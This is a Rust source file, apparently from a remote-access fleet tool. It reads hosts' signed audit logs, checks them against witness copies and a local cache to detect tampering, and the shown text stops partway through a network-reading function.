//! Which devices opened the fleet's computers, and how: each host's audit
//! log, read from an admin device (`pace_network::audit`), its
//! two halves of each action put together, newest first. `pace activity`
//! and the apps' Recent Activity both use this.
//!
//! A host's log is that host's word. Two things stand beside it. The
//! fleet's other hosts keep each line a host hands them as it is written
//! (`pace_network::witness`), and this reads their copies too. And this
//! device keeps what it read ([`Kept`]), so a line it has seen once cannot
//! change later without it noticing. Each entry is shown from the copy
//! furthest from the computer it is about, and says who holds it
//! ([`Held`]); a copy that disagrees with the computer's own log is said
//! out loud ([`Activity::dispute`]).
//!
//! What a witness or this device holds about a computer is shown whatever
//! that computer says now, and whether or not it answers. Its own log is
//! one voice among the three, and the one a program running there as its
//! user can rewrite: what it sends counts only where the computer's key
//! signed it, it never decides which of the others' entries are looked
//! at, and a computer that is off is still shown from the copies.

use crate::{Paths, Resolver, now_secs};

use pace_network::{Fingerprint, Identity, exchange, fleet::FleetDir};
use pace_protocol::control::{AuditLine, Purpose};
use serde::{Deserialize, Serialize};
use std::{
    collections::{BTreeMap, HashMap},
    io::{BufRead, Write},
    net::SocketAddr,
    path::PathBuf,
    time::Duration,
};

/// An entry in words, the same in the app, on the phone and in `fleet
/// activity`: what the device did, and the part of its summary still to
/// show apart (a kept shell's name), if any.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Said {
    /// After who did it: "opened the screen".
    pub doing: String,
    /// What to show beside it, as it was written: never words.
    pub detail: Option<String>,
}

/// `action` and `summary` of an entry, in words ([`Said`]).
pub fn said(action: &str, summary: &str) -> Said {
    use pace_network::witness::device_action as a;
    let detail = (!summary.is_empty()).then(|| summary.to_owned());
    let (doing, detail) = match action {
        a::VIEW => ("opened the screen".to_owned(), None),
        a::TAKE_OVER if summary.is_empty() => ("disconnected the other devices".to_owned(), None),
        a::TAKE_OVER => (format!("disconnected {summary} from the screen"), None),
        a::SSH_LOGIN => ("logged in with SSH".to_owned(), None),
        a::KEPT_NEW => (
            "opened a terminal that keeps running".to_owned(),
            named(detail),
        ),
        a::KEPT_ATTACH => ("reopened a running terminal".to_owned(), named(detail)),
        a::KEPT_END => ("ended a running terminal".to_owned(), named(detail)),
        a::KEPT_RENAME => ("renamed a running terminal to".to_owned(), detail),
        // A guest's entries, as the host writes them (pace-host's
        // `guests::action`): the invite's number and the addresses it was
        // heard at say nothing to a person, and are left out.
        GUEST_INVITE if summary.contains("letting the first device in") => (
            "made a guest invite that lets the first device in without asking".to_owned(),
            None,
        ),
        GUEST_INVITE => ("made a guest invite".to_owned(), None),
        GUEST_JOIN => ("came in with an invite".to_owned(), None),
        GUEST_GRANT => match summary.split_once(": ") {
            Some((guest, what)) => (format!("gave {} {what}", guest_called(guest)), None),
            None => ("gave a guest more".to_owned(), None),
        },
        GUEST_REVOKE => match summary.split_once(": ") {
            Some((guest, what)) => (
                format!("took {what} back from {}", guest_called(guest)),
                None,
            ),
            None => ("took something back from a guest".to_owned(), None),
        },
        GUEST_END => {
            let (whose, why) = summary.split_once(": ").unwrap_or((summary, ""));
            let whose = match whose.split_once(" (") {
                Some((_, name)) => format!(
                    "{}'s guest invite",
                    guest_called(name.trim_end_matches(')'))
                ),
                None => "a guest invite".to_owned(),
            };
            match why {
                "" => (format!("ended {whose}"), None),
                why => (format!("ended {whose}: {why}"), None),
            }
        }
        GUEST_REFUSED => (
            "kept getting a guest invite's proof wrong, so it was refused".to_owned(),
            None,
        ),
        // Only a host newer than this program writes another.
        other => (
            format!("did something this version doesn't name ({other})"),
            detail,
        ),
    };
    Said { doing, detail }
}

/// What a computer's audit log calls what happens to its guests (written
/// by pace-host's `guests::action`, docs/protocol.md, section 11.1).
const GUEST_INVITE: &str = "guest_invite";
const GUEST_JOIN: &str = "guest_join";
const GUEST_GRANT: &str = "guest_grant";
const GUEST_REVOKE: &str = "guest_revoke";
const GUEST_END: &str = "guest_end";
const GUEST_REFUSED: &str = "guest_refused";

/// A guest as an entry names it: "Guest: Sam" is Sam; "the guest of
/// invite 7" is the guest.
fn guest_called(written: &str) -> String {
    match written.strip_prefix("Guest: ") {
        Some(name) => name.to_owned(),
        None if written.starts_with("the guest of invite") => "the guest".to_owned(),
        None => written.to_owned(),
    }
}

/// A kept shell's name, when a person gave it one: the names a shell gets
/// by itself (`tab-443f4a`) say nothing.
fn named(detail: Option<String>) -> Option<String> {
    detail.filter(|name| {
        !name
            .strip_prefix("tab-")
            .is_some_and(|rest| !rest.is_empty() && rest.chars().all(|c| c.is_ascii_hexdigit()))
    })
}

/// How an action ended, as the log says.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Status {
    /// It was done.
    Done,
    /// The host refused it; why.
    Refused(String),
    /// It was allowed and failed; why.
    Failed(String),
    /// Started, with no end in what was read: still running, or the host
    /// stopped before it ended.
    Started,
}

/// Who holds an entry besides the computer it is about.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Held {
    /// Another computer of the fleet: `by` took it. `more` others hold
    /// it too.
    Elsewhere {
        /// The computer that took it.
        by: String,
        /// How many others hold it too.
        more: usize,
    },
    /// No other computer, but this device read it at `since` (seconds
    /// since the Unix epoch) and has kept it.
    Here {
        /// When this device read it, in seconds since the Unix epoch.
        since: u64,
    },
    /// Only the computer itself: its own word, which it could still
    /// change.
    HostOnly,
}

impl Held {
    /// A few words for a table.
    pub fn words(&self) -> String {
        match self {
            Held::Elsewhere { by, more } => match more {
                0 => by.clone(),
                n => format!("{by} +{n}"),
            },
            Held::Here { .. } => "this device".to_owned(),
            Held::HostOnly => "nowhere else".to_owned(),
        }
    }
}

/// One thing a device did on one computer.
#[derive(Debug, Clone)]
pub struct Activity {
    /// The computer it was done on, by its name in the roster.
    pub host: String,
    /// Its number in that computer's log.
    pub seq: u64,
    /// UTC, `2026-11-18T14:03:09Z`.
    pub time: String,
    /// The device, by its name in the roster.
    pub device: String,
    /// The tailnet node it came from.
    pub node: String,
    /// What was done, as the log names it. [`said`] puts it in words.
    pub action: String,
    /// What was asked, without contents.
    pub summary: String,
    /// How it ended.
    pub status: Status,
    /// The log's own result line for its end.
    pub result: String,
    /// Who holds the entry besides the computer.
    pub held: Held,
    /// What the computer's own log says differently, when it does: the
    /// entry was changed there, or is gone. What is shown is the copy.
    pub dispute: Option<String>,
}

/// What one host answered.
#[derive(Debug, Clone)]
pub enum HostLog {
    /// The host's log was read.
    Read {
        /// Entries the host's log holds in all.
        total: u64,
        /// Its hash chain is intact, and no copy disagrees with it.
        intact: bool,
        /// What is wrong, in words: where its chain breaks, and each
        /// entry a copy holds differently.
        problems: Vec<String>,
        /// The computers that keep its entries, as they answered.
        witnesses: Vec<String>,
        /// How many of the entries read nothing else holds.
        unheld: usize,
    },
    /// The host could not be reached or refused; why.
    NotRead(String),
}

/// What the fleet's computers said their devices did: every entry read,
/// and how reading each computer went.
pub struct Read {
    /// Newest first.
    pub activity: Vec<Activity>,
    /// Each host of the fleet, by name, and how reading it went.
    pub hosts: Vec<(String, HostLog)>,
}

/// Entries read from each host, at most.
pub const PER_HOST: u32 = pace_protocol::control::MAX_AUDIT_READ;

/// A line of this device's own copy of a host's log: what the host said
/// when this device read it, and when.
#[derive(Debug, Clone, Serialize, Deserialize)]
struct Seen {
    seen: u64,
    entry: AuditLine,
}

/// What this device keeps of the hosts' logs it has read: one file a
/// host, in `audit-seen/` beside its fleet folder, readable only by its
/// user. Lines are only added.
pub struct Kept {
    dir: PathBuf,
}

impl Kept {
    /// What this device keeps for the fleet at `paths`. Nothing is read or
    /// made yet.
    pub fn new(paths: &Paths) -> Self {
        Self {
            dir: paths.beside_fleet().join("audit-seen"),
        }
    }

    fn path(&self, host: &Fingerprint) -> PathBuf {
        self.dir
            .join(format!("{}.jsonl", hex::encode(host.as_bytes())))
    }

    fn read(&self, host: &Fingerprint) -> BTreeMap<u64, Seen> {
        let Ok(file) = std::fs::File::open(self.path(host)) else {
            return BTreeMap::new();
        };
        let mut seen = BTreeMap::new();
        for line in std::io::BufReader::new(file).lines().map_while(Result::ok) {
            if let Ok(one) = serde_json::from_str::<Seen>(&line) {
                // The first reading of an entry is the one kept.
                seen.entry(one.entry.seq).or_insert(one);
            }
        }
        seen
    }

    fn add(&self, host: &Fingerprint, lines: &[Seen]) -> std::io::Result<()> {
        if lines.is_empty() {
            return Ok(());
        }
        std::fs::create_dir_all(&self.dir)?;
        let path = self.path(host);
        if !path.exists() {
            pace_network::write_private(&path, b"")?;
        }
        let mut out = String::new();
        for line in lines {
            out.push_str(&serde_json::to_string(line).expect("a line serializes"));
            out.push('\n');
        }
        std::fs::OpenOptions::new()
            .append(true)
            .open(path)?
            .write_all(out.as_bytes())
    }
}

/// What was read about one host: its own log, and each copy of it.
struct About {
    /// The host's own log, as it answered; `None` when it did not.
    own: Option<pace_network::audit::Entries>,
    /// Each witness that answered, by name, with what it holds.
    copies: Vec<(String, pace_network::audit::Entries)>,
    /// The key the roster gives the host this is about, when a copy or
    /// the host itself showed it: every line is checked against it, and a
    /// copy that is not signed by it is no evidence at all.
    key: Option<pace_network::DevicePublic>,
    /// The keys that computer signed with before `key`, each one this
    /// device's own roster says became `key` ([`vouched`]): a line one of
    /// them signed is that computer's as much as one `key` signed.
    earlier: Vec<pace_network::DevicePublic>,
}

impl About {
    /// Which lines of the computer's own log are its word: signed by the
    /// key it holds now, or by an earlier one for an entry numbered before
    /// the first the key held now signed. A key that was replaced signs
    /// nothing after its successor began, so a copy of it, which the
    /// service replaced it for fear of, cannot write entries that pass for
    /// the computer's later ones. With no key to check against, which a
    /// computer that answered always has, every line.
    fn counts(&self) -> impl Fn(&AuditLine) -> bool + '_ {
        let sent: &[AuditLine] = self.own.as_ref().map_or(&[], |o| &o.entries);
        let now = |l: &AuditLine| {
            self.key
                .as_ref()
                .is_some_and(|k| pace_network::witness::reader_signed(l, k))
        };
        let began = sent.iter().filter(|l| now(l)).map(|l| l.seq).min();
        move |l: &AuditLine| {
            self.key.is_none()
                || now(l)
                || (began.is_none_or(|first| l.seq < first)
                    && self
                        .earlier
                        .iter()
                        .any(|k| pace_network::witness::reader_signed(l, k)))
        }
    }

    /// Whether a key of this computer's signed exactly the words shown.
    fn proven(&self, line: &AuditLine) -> bool {
        self.keys()
            .any(|k| pace_network::witness::reader_proven(line, k))
    }

    fn keys(&self) -> impl Iterator<Item = &pace_network::DevicePublic> {
        self.key.iter().chain(&self.earlier)
    }
}

/// The keys `host` names as its earlier ones (`named`, base64) that this
/// device's own roster says became `now`, the key it holds now: a system
/// service replaced it (`pace rekey`). The roster is signed by the fleet's
/// key, so a key named here and not there counts for nothing: the lines it
/// signed are not `host`'s, and that is said.
fn vouched(
    host: &str,
    roster: &pace_network::fleet::Roster,
    now: &Fingerprint,
    named: &[String],
    problems: &mut Vec<String>,
) -> Vec<pace_network::DevicePublic> {
    let mut keys: Vec<pace_network::DevicePublic> = Vec::new();
    for text in named.iter().take(pace_protocol::control::MAX_AUDIT_EARLIER) {
        match pace_network::DevicePublic::from_base64(text) {
            Some(key) if roster.key_became(&key.fingerprint(), now) => {
                if !keys.contains(&key) {
                    keys.push(key);
                }
            }
            Some(key) => problems.push(format!(
                "{host} counts entries signed by a key ({}) the fleet's list doesn't say was ever \
                 {host}'s: they aren't counted as {host}'s",
                key.fingerprint()
            )),
            None => problems.push(format!(
                "{host} names an earlier key of its own that isn't a key: it is left out"
            )),
        }
    }
    keys
}

/// Two copies one witness keeps of the same computer's log, under the key
/// it holds now and under an earlier one, as one.
fn joined(
    mut a: pace_network::audit::Entries,
    b: pace_network::audit::Entries,
) -> pace_network::audit::Entries {
    a.entries.extend(b.entries);
    // Each number once, the copy under the newer key first.
    a.entries.sort_by_key(|l| l.seq);
    a.entries.dedup_by_key(|l| l.seq);
    a.total += b.total;
    a.intact &= b.intact;
    a.problems.extend(b.problems);
    a
}

/// A copy of a host's log with everything the host did not sign taken
/// out. A witness keeps a file of lines in its own data folder, and the admin device is shown the copy in preference to the
/// host's own log, so without this a host of the fleet could write
/// whatever it liked into another host's record. What is left is lines
/// carrying that host's own signature.
fn signed_copy(
    host: &str,
    witness: &str,
    key: Option<&pace_network::DevicePublic>,
    copy: &pace_network::audit::Entries,
    problems: &mut Vec<String>,
) -> Option<pace_network::audit::Entries> {
    let Some(key) = key else {
        problems.push(format!(
            "{witness} holds entries it says are {host}'s, and {host}'s key couldn't be had to \
             check them against: they are left out"
        ));
        return None;
    };
    // The key the witness wrote down must be the key the roster gives
    // the host; then every line is checked against it.
    if let Some(named) = &copy.signer
        && pace_network::DevicePublic::from_base64(named).as_ref() != Some(key)
    {
        problems.push(format!(
            "{witness}'s copy of {host}'s log names another key than the fleet's list gives \
             {host}: the whole copy is left out"
        ));
        return None;
    }
    let (kept, dropped): (Vec<_>, Vec<_>) = copy
        .entries
        .iter()
        .cloned()
        .partition(|line| pace_network::witness::reader_signed(line, key));
    if !dropped.is_empty() {
        let which: Vec<String> = dropped.iter().take(8).map(|l| l.seq.to_string()).collect();
        problems.push(format!(
            "{witness} holds {} entr{} it says are {host}'s that {host} didn't sign (number{} \
             {}{}): they are left out, and nothing of {host}'s record rests on them",
            dropped.len(),
            if dropped.len() == 1 { "y" } else { "ies" },
            if dropped.len() == 1 { "" } else { "s" },
            which.join(", "),
            if dropped.len() > which.len() {
                ", …"
            } else {
                ""
            }
        ));
    }
    Some(pace_network::audit::Entries {
        total: kept.len() as u64,
        entries: kept,
        intact: copy.intact,
        problems: copy.problems.clone(),
        signer: copy.signer.clone(),
        earlier: Vec::new(),
    })
}

/// One entry of a host's log, settled: the line to show, who holds it,
/// and what the host's own log says differently.
struct Settled {
    line: AuditLine,
    held: Held,
    dispute: Option<String>,
}

/// Compares a host's own log with the copies of it. Each entry is taken
/// from a witness when one holds it, else from this device's copy, else
/// from the host; an entry the host's log holds differently, or no longer
/// holds, is said.
///
/// Every entry a witness or this device holds is settled, whatever the
/// host sent. The host's answer does not decide where the comparison
/// begins ("no older than the oldest it sent"): then a log replaced by
/// one with more lines, or an answer of a single entry with a number past
/// all the others, would leave every copy unread and unmentioned. And of
/// what the host sends, only the lines its key signed are its word: a program
/// running as the host's user can write the file, and a line it wrote is
/// nobody's entry.
fn settle(host: &str, about: &About, seen: &BTreeMap<u64, Seen>) -> (Vec<Settled>, Vec<String>) {
    let mut problems = Vec::new();
    // What the host sent, oldest first, and which of it its key signed.
    // (With no key to check against, which a host that answered always
    // has, nothing can be said against a line.)
    let sent: &[AuditLine] = about.own.as_ref().map_or(&[], |o| &o.entries);
    let host_signed = about.counts();
    let own: HashMap<u64, &AuditLine> = sent
        .iter()
        .filter(|l| host_signed(l))
        .map(|l| (l.seq, l))
        .collect();
    let unsigned: Vec<u64> = sent
        .iter()
        .filter(|l| !host_signed(l))
        .map(|l| l.seq)
        .collect();
    if !unsigned.is_empty() {
        let which: Vec<String> = unsigned.iter().take(8).map(u64::to_string).collect();
        problems.push(format!(
            "{} of the entries {host}'s own log sent {} not signed by {host}'s key (number{} \
             {}{}): that log was changed on {host}. {} left out",
            unsigned.len(),
            if unsigned.len() == 1 { "is" } else { "are" },
            if unsigned.len() == 1 { "" } else { "s" },
            which.join(", "),
            if unsigned.len() > which.len() {
                ", …"
            } else {
                ""
            },
            if unsigned.len() == 1 {
                "It's"
            } else {
                "They are"
            },
        ));
    }
    // A log that was only ever added to numbers its entries one after
    // another, and its newest has the number of entries it holds. A host
    // that says its log is intact and sends something else has a log
    // that was renumbered: one entry numbered past all the others, say.
    let (lo, hi) = (sent.first().map(|l| l.seq), sent.last().map(|l| l.seq));
    let renumbered = about.own.as_ref().is_some_and(|o| {
        o.problems.is_empty()
            && (sent
                .windows(2)
                .any(|w| w[1].seq != w[0].seq.wrapping_add(1))
                || hi.is_some_and(|hi| hi != o.total))
    });
    if renumbered && let Some(own) = &about.own {
        problems.push(format!(
            "{host}'s own log isn't numbered as a log that was only added to: it says it holds {} \
             entr{} and its newest is number {}. That log was changed on {host}",
            own.total,
            if own.total == 1 { "y" } else { "ies" },
            hi.unwrap_or(0)
        ));
    }
    let changed = !unsigned.is_empty() || renumbered;
    // Whether the host's answer says anything about an entry: it sent
    // that stretch of its log (from the oldest it sent on, where an entry
    // missing, or newer than its newest, is gone), or it sent nothing.
    // An entry older than the oldest it sent was not read.
    let answered = about.own.is_some();
    let covered = |seq: u64| answered && lo.is_none_or(|lo| seq >= lo);

    // Each copy by number, and every number anyone holds.
    let copies: Vec<(&str, HashMap<u64, &AuditLine>)> = about
        .copies
        .iter()
        .map(|(name, copy)| {
            (
                name.as_str(),
                copy.entries.iter().map(|l| (l.seq, l)).collect(),
            )
        })
        .collect();
    let mut numbers: Vec<u64> = own.keys().copied().collect();
    for (_, copy) in &copies {
        numbers.extend(copy.keys().copied());
    }
    numbers.extend(seen.keys().copied());
    numbers.sort_unstable();
    numbers.dedup();

    let mut settled = Vec::new();
    for seq in numbers {
        // The witnesses that hold this number, the one that was waited
        // for first.
        let mut holders: Vec<(&str, &AuditLine)> = copies
            .iter()
            .filter_map(|(name, copy)| Some((*name, *copy.get(&seq)?)))
            .collect();
        holders.sort_by_key(|(_, l)| l.received);
        let here = seen.get(&seq);
        let theirs = own.get(&seq).copied();
        let (line, held) = match (holders.first(), here) {
            (Some((by, line)), _) => {
                let agree = holders.iter().filter(|(_, l)| l.hash == line.hash).count();
                (
                    (*line).clone(),
                    Held::Elsewhere {
                        by: (*by).to_owned(),
                        more: agree - 1,
                    },
                )
            }
            (None, Some(seen)) => (seen.entry.clone(), Held::Here { since: seen.seen }),
            (None, None) => match theirs {
                Some(line) => (line.clone(), Held::HostOnly),
                None => continue,
            },
        };
        let keeper = match &held {
            Held::Elsewhere { by, .. } => by.clone(),
            _ => "this device".to_owned(),
        };
        // Which line's words are word for word what the host signed. A
        // copy's texts are cut to 512 characters on the way, so a long
        // entry's words cannot be proven from one; where the host's own
        // line proves itself and the copy's words do not, the host's
        // words are shown and nothing is said against it. The entry's
        // identity is its hash, which only the host can sign.
        let proven = |l: &AuditLine| about.proven(l);
        let (line, held) = match (theirs, &held) {
            (Some(theirs), Held::Elsewhere { .. })
                if theirs.hash == line.hash && proven(theirs) && !proven(&line) =>
            {
                (theirs.clone(), held)
            }
            _ => (line, held),
        };
        let dispute = match theirs {
            _ if held == Held::HostOnly => None,
            // The same entry: the words may be rendered differently (a
            // copy cuts long ones), and that is no accusation.
            Some(theirs) if theirs.hash == line.hash && (proven(theirs) || !proven(&line)) => None,
            Some(_) => Some(format!(
                "entry {seq} was changed on {host} after {keeper} took it: what is shown is \
                 {keeper}'s copy"
            )),
            // The host's log has a line at that number its key did not
            // sign: not the entry the keeper took.
            None if unsigned.contains(&seq) => Some(format!(
                "entry {seq} was changed on {host} after {keeper} took it: what is shown is \
                 {keeper}'s copy"
            )),
            None if covered(seq) => Some(format!(
                "entry {seq} is gone from {host}'s own log: what is shown is {keeper}'s copy"
            )),
            // Older than anything the host sent, from a log that was
            // changed: whether it is still there was not read, and what
            // was read cannot be relied on to say.
            None if changed => Some(format!(
                "entry {seq} isn't in what {host}'s own log sent, and that log was changed: what \
                 is shown is {keeper}'s copy"
            )),
            // The host did not answer, or the entry is older than what
            // was read of an honest-looking log: nothing to compare.
            None => None,
        };
        settled.push(Settled {
            line,
            held,
            dispute,
        });
    }
    (settled, problems)
}

/// Most entries' disputes a host's problems list in words; the entries
/// themselves each carry their own.
const DISPUTES_LISTED: usize = 20;

/// What is listed for one host, and what is said about its record.
struct Listed {
    /// Its newest [`PER_HOST`] actions, newest first.
    activity: Vec<Activity>,
    /// What does not hold together: about its own log as a whole, and
    /// each listed entry a copy holds differently.
    problems: Vec<String>,
    /// How many of the entries listed nothing but the host holds.
    unheld: usize,
    /// What its own log said, signed by its key, that this device had
    /// not read yet: to keep.
    fresh: Vec<Seen>,
}

/// Settles one host and picks what to list: the newest [`PER_HOST`]
/// actions anyone holds of it.
fn list_host(
    host: &str,
    about: &About,
    seen: &BTreeMap<u64, Seen>,
    device: Option<&str>,
    now: u64,
) -> Listed {
    let (settled, mut problems) = settle(host, about, seen);
    let counts = about.counts();
    let fresh = match &about.own {
        Some(own) if about.key.is_some() => own
            .entries
            .iter()
            .filter(|l| !seen.contains_key(&l.seq))
            .filter(|l| counts(l))
            .map(|l| Seen {
                seen: now,
                entry: l.clone(),
            })
            .collect(),
        _ => Vec::new(),
    };
    let mut activity = fold(host, settled);
    if let Some(device) = device {
        activity.retain(|a| a.device.eq_ignore_ascii_case(device));
    }
    activity.sort_by_key(|a| std::cmp::Reverse(a.seq));
    activity.truncate(PER_HOST as usize);
    let disputes: Vec<&String> = activity.iter().filter_map(|a| a.dispute.as_ref()).collect();
    problems.extend(disputes.iter().take(DISPUTES_LISTED).map(|d| (*d).clone()));
    if disputes.len() > DISPUTES_LISTED {
        problems.push(format!(
            "and {} more entries of {host}'s that a copy holds differently, each marked",
            disputes.len() - DISPUTES_LISTED
        ));
    }
    Listed {
        unheld: activity.iter().filter(|a| a.held == Held::HostOnly).count(),
        activity,
        problems,
        fresh,
    }
}

/// Puts each action's two entries together, and its status in words.
fn fold(host: &str, lines: Vec<Settled>) -> Vec<Activity> {
    let ends: HashMap<u64, &Settled> = lines
        .iter()
        .filter(|l| l.line.step.as_deref() == Some("after"))
        .filter_map(|l| l.line.of.map(|of| (of, l)))
        .collect();
    let status_of = |result: &str| {
        if let Some(why) = result.strip_prefix("refused: ") {
            Status::Refused(why.to_owned())
        } else if let Some(why) = result.strip_prefix("failed: ") {
            Status::Failed(why.to_owned())
        } else if result == "starting" {
            Status::Started
        } else {
            Status::Done
        }
    };
    lines
        .iter()
        .filter(|l| l.line.step.as_deref() != Some("after"))
        .map(|s| {
            let l = &s.line;
            let end = ends.get(&l.seq);
            let result = end.map_or(l.result.clone(), |e| e.line.result.clone());
            Activity {
                host: host.to_owned(),
                seq: l.seq,
                time: l.time.clone(),
                device: l.device.clone(),
                node: l.node.clone(),
                action: l.action.clone(),
                summary: l.summary.clone(),
                status: status_of(&result),
                result,
                held: s.held.clone(),
                dispute: s
                    .dispute
                    .clone()
                    .or_else(|| end.and_then(|e| e.dispute.clone())),
            }
        })
        .collect()
}

/// Reads every host's audit log, at most [`PER_HOST`] entries each, at
/// once, with what each host keeps of the others'. Only on a device
/// holding the root key: hosts refuse anyone else. `device` keeps only
/// that device's actions.
pub async fn read(paths: &Paths, device: Option<&str>, resolver: Resolver) -> anyhow::Result<Read> {
    let fleet = paths.fleet()?;
    // A device that holds no key is told where to go; one whose key could
    // not be had now (Face ID declined on a phone) is told that instead.
    anyhow::ensure!(
        paths.holds_root_key(),
        "only an admin device (one holding its fleet key) can read the computers' audit logs: run \
         this there"
    );
    let root = paths.root_key("read what was done on your fleet's computers")?;
    let root = std::sync::Arc::new(root);
    let viewer = std::sync::Arc::new(paths.viewer()?);
    let hosts: Vec<(String, Fingerprint)> = fleet
        .roster
        .members
        .iter()
        .filter_map(|m| Some((m.name.clone(), m.host?)))
        .collect();
    let mut jobs = Vec::new();
    for member in &fleet.roster.members {
        let Some(host) = member.host else { continue };
        let name = member.name.clone();
        let Some(address) = member.address.clone() else {
            jobs.push((name, host, None));
            continue;
        };
        let (dir, viewer, resolver, root) = (
            paths.fleet.clone(),
            viewer.clone(),
            resolver.clone(),
            root.clone(),
        );
        // Each other host's copies, under the key it holds now and under
        // each the roster says it held before: a witness keeps what a host
        // sent under the key that signed it.
        let others: Vec<Fingerprint> = hosts
            .iter()
            .map(|(_, key)| *key)
            .filter(|key| *key != host)
            .flat_map(|key| std::iter::once(key).chain(fleet.roster.earlier_keys(&key)))
            .collect();
        let local = paths.local_host_addr(&host);
        jobs.push((
            name,
            host,
            Some(tokio::spawn(async move {
                if let Some(addr) = local
                    && let Ok(ans) = read_one(&dir, &root, &viewer, host, addr, &others).await
                {
                    return Ok(ans);
                }
                let target = resolver(address).await?;
                read_one(&dir, &root, &viewer, host, target.addr, &others).await
            })),
        ));
    }
    // What each host said: its own log, and what it keeps of the others.
    let mut said: Vec<(String, Fingerprint, anyhow::Result<Answer>)> = Vec::new();
    for (name, host, job) in jobs {
        let answer = match job {
            Some(job) => job.await?,
            None => Err(anyhow::anyhow!("no address in the fleet's list")),
        };
        said.push((name, host, answer));
    }
    let kept = Kept::new(paths);
    let now = now_secs();
    let mut activity = Vec::new();
    let mut logs = Vec::new();
    // The roster as the exchanges with the hosts left it: one of them may
    // have brought a key change another admin device signed.
    let roster = paths.fleet().map_or(fleet.roster, |f| f.roster);
    for (name, host, answer) in &said {
        // The host's key, as the roster gives it: every copy of its log
        // is checked against it, so a copy is evidence of what that host
        // signed and of nothing else. Taken from the host itself where it
        // answered (the connection is pinned to that key), and otherwise
        // from what a witness wrote down, which must match the roster:
        // a host that is off, or refuses, is still shown from the copies.
        let key = answer
            .as_ref()
            .ok()
            .and_then(|a| a.key.clone())
            .or_else(|| {
                said.iter()
                    .filter_map(|(_, _, answer)| {
                        answer.as_ref().ok()?.kept.get(host)?.signer.as_deref()
                    })
                    .find_map(pace_network::DevicePublic::from_base64)
            })
            .filter(|k| k.fingerprint() == *host);
        let mut signing = Vec::new();
        // The keys it signed with before, as it names them and this
        // device's roster vouches for them.
        let earlier_keys = roster.earlier_keys(host);
        let mut earlier = answer.as_ref().map_or_else(
            |_| Vec::new(),
            |a| vouched(name, &roster, host, &a.own.earlier, &mut signing),
        );
        let mut copies: Vec<(String, pace_network::audit::Entries)> = Vec::new();
        for (witness, witness_key, answer) in &said {
            let Ok(answer) = answer else { continue };
            if witness_key == host {
                continue;
            }
            let mut copy = answer
                .kept
                .get(host)
                .and_then(|copy| signed_copy(name, witness, key.as_ref(), copy, &mut signing));
            // What it keeps under each earlier key, checked against that
            // key: the one the computer named, or the one the witness wrote
            // down, which must be the key the roster names.
            for old in &earlier_keys {
                let Some(held) = answer.kept.get(old).filter(|c| !c.entries.is_empty()) else {
                    continue;
                };
                let old_key = earlier
                    .iter()
                    .find(|k| k.fingerprint() == *old)
                    .cloned()
                    .or_else(|| {
                        held.signer
                            .as_deref()
                            .and_then(pace_network::DevicePublic::from_base64)
                            .filter(|k| k.fingerprint() == *old)
                    });
                let Some(held) = signed_copy(name, witness, old_key.as_ref(), held, &mut signing)
                else {
                    continue;
                };
                if let Some(old_key) = old_key
                    && !earlier.contains(&old_key)
                {
                    earlier.push(old_key);
                }
                copy = Some(match copy {
                    Some(copy) => joined(copy, held),
                    None => held,
                });
            }
            if let Some(copy) = copy {
                copies.push((witness.clone(), copy));
            }
        }
        let about = About {
            own: answer.as_ref().ok().map(|a| clone(&a.own)),
            copies,
            key,
            earlier,
        };
        // What this device read of it under its earlier keys too.
        let mut seen = kept.read(host);
        for old in &earlier_keys {
            for (seq, one) in kept.read(old) {
                seen.entry(seq).or_insert(one);
            }
        }
        let listed = list_host(name, &about, &seen, device, now);
        // This device keeps what the host said that it had not read yet.
        if let Err(e) = kept.add(host, &listed.fresh) {
            tracing::warn!("cannot keep what {name}'s audit log said: {e}");
        }
        let witnesses: Vec<String> = about
            .copies
            .iter()
            .filter(|(_, c)| c.total > 0)
            .map(|(w, _)| w.clone())
            .collect();
        let mut problems = about
            .own
            .as_ref()
            .map_or_else(Vec::new, |own| own.problems.clone());
        for (witness, copy) in &about.copies {
            problems.extend(copy.problems.iter().map(|p| format!("{witness} says: {p}")));
        }
        problems.extend(signing);
        problems.extend(listed.problems);
        let log = match (&about.own, answer) {
            (Some(own), _) => HostLog::Read {
                total: own.total,
                intact: own.intact && problems.is_empty(),
                problems,
                witnesses,
                unheld: listed.unheld,
            },
            // It did not answer. What others hold of its log is listed
            // all the same, and the reason says so: the list is then the
            // copies' word, with nothing of its own to set beside them.
            (None, answer) => {
                let mut why = match answer {
                    Err(e) => format!("{e:#}"),
                    Ok(_) => "it sent nothing".to_owned(),
                };
                if !listed.activity.is_empty() {
                    let mut holders = witnesses.clone();
                    if listed
                        .activity
                        .iter()
                        .any(|a| matches!(a.held, Held::Here { .. }))
                    {
                        holders.push("this device".to_owned());
                    }
                    why.push_str(&format!(
                        ". What is listed for {name} is what {} of its log, with nothing of its \
                         own to compare",
                        match holders.as_slice() {
                            [one] if one == "this device" => "this device read".to_owned(),
                            [one] => format!("{one} holds"),
                            many => format!("{} hold", many.join(" and ")),
                        }
                    ));
                }
                for problem in &problems {
                    why.push_str("; ");
                    why.push_str(problem);
                }
                HostLog::NotRead(why)
            }
        };
        logs.push((name.clone(), log));
        activity.extend(listed.activity);
    }
    activity.sort_by(|a, b| b.time.cmp(&a.time).then(b.seq.cmp(&a.seq)));
    Ok(Read {
        activity,
        hosts: logs,
    })
}

fn clone(entries: &pace_network::audit::Entries) -> pace_network::audit::Entries {
    pace_network::audit::Entries {
        entries: entries.entries.clone(),
        total: entries.total,
        intact: entries.intact,
        problems: entries.problems.clone(),
        signer: entries.signer.clone(),
        earlier: entries.earlier.clone(),
    }
}

/// What one host answered: its own log, and what it keeps of each other
/// host's.
struct Answer {
    own: pace_network::audit::Entries,
    kept: HashMap<Fingerprint, pace_network::audit::Entries>,
    /// The key the host proved on the connection its log came over: the
    /// one the roster pinned, so every line of its own log and every copy
    /// of it can be checked against it.
    key: Option<pace_network::DevicePublic>,
}

async fn read_one(
    dir: &FleetDir,
    root: &pace_network::fleet::RootKey,
    viewer: &Identity,
    host: Fingerprint,
    addr: SocketAddr,
    others: &[Fingerprint],
) -> anyhow::Result<Answer> {
    let session = tokio::time::timeout(
        Duration::from_secs(5),
        pace_network::connect(addr, viewer, pace_network::ServerTrust::Pinned(host)),
    )
    .await
    .map_err(|_| anyhow::anyhow!("didn't answer"))??;
    let answer = async {
        exchange::client(
            &session.conn,
            dir,
            viewer.fingerprint(),
            host,
            Purpose::Audit,
            None,
        )
        .await?;
        let own =
